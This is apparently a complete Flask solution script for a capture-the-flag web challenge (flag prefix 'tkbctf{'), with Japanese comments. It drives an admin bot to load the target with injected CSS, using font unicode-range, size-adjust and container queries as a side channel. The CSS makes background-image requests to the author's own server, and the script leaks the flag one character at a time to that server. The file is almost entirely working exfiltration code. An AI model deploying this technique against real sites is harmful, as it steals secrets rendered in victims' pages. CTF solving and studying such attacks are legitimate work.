from flask import Flask, request, redirect
import sys
import os

app = Flask(__name__)

# ==========================================
MY_URL = "https://ctflagr.onrender.com"
TARGET_URL = "http://web:3000"
KNOWN_FLAG = "tkbctf{"
# ==========================================

@app.route('/s')
def start():
    """Botに踏ませる起点ページ。JSを使ってBotに攻撃を連続実行させる"""
    global KNOWN_FLAG
    print(f"[*] Attack Orchestrator Started! Current Flag: {KNOWN_FLAG}", file=sys.stderr)
    
    current_pos = len(KNOWN_FLAG)
    # 20pxの等幅フォント(12px) + スペース(12px) = 1文字あたり24px の計算
    width_px = (current_pos + 1) * 24 
    
    html = f"""
    <!DOCTYPE html>
    <html>
    <body>
    <h1>Attack Running...</h1>
    <script>
    const target = "{TARGET_URL}";
    const my_url = "{MY_URL}";
    // 偽陽性を防ぐため、プレフィックスに含まれる文字は後回しにするか推測します
    const charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_}}".split("");
    let current_pos = {current_pos};
    let width_px = {width_px};
    
    // PlaywrightのBotに別ウィンドウを開かせ、そこで連続テストを行う
    let win = window.open('about:blank', 'attack_win');
    let i = 0;
    
    let interval = setInterval(() => {{
        if (i >= charset.length) {{
            clearInterval(interval);
            return;
        }}
        let char = charset[i++];
        let safe_char = encodeURIComponent(char);
        let hex_code = char.charCodeAt(0).toString(16).toUpperCase();
        
        let css = `
        @font-face {{ font-family: 'probe'; src: local('monospace'); unicode-range: U+${{hex_code}}; size-adjust: 10000%; }}
        html {{ container-type: inline-size; height: 100vh; overflow-y: auto; overflow-x: hidden; }}
        body::before {{ content: var(--flag); display: block; font-family: monospace; font-size: 20px; white-space: pre-wrap; word-break: normal; width: ${{width_px}}px; }}
        body::first-line {{ font-family: 'probe', monospace; }}
        @container (max-width: 800px) {{ body {{ background-image: url(${{my_url}}/l?c=${{safe_char}}&p=${{current_pos}}) !important; }} }}
        `;
        
        css = css.replace(/\\n/g, '').replace(/\\s+/g, ' ');
        // 250ms間隔で次の文字のテストURLへ書き換える
        win.location = target + "/?sep=%20&css=" + encodeURIComponent(css);
    }}, 250);
    </script>
    </body>
    </html>
    """
    return html

@app.route('/l')
def leak():
    global KNOWN_FLAG
    char = request.args.get('c')
    pos = request.args.get('p', type=int)

    # 1行目に既に存在する文字(t,k,b,c,f)は常に反応してしまうため無視する
    if char in "tkbcf{" and pos == len(KNOWN_FLAG):
        print(f"[*] Ignored prefix false positive: {char}", file=sys.stderr)
        return b'GIF...', 200, {'Content-Type': 'image/gif'}

    if char and pos == len(KNOWN_FLAG):
        KNOWN_FLAG += char
        print(f"[+] BOOM! Leaked: {KNOWN_FLAG}", file=sys.stderr)

    return b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;', 200, {'Content-Type': 'image/gif'}

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 10000))
    app.run(host='0.0.0.0', port=port)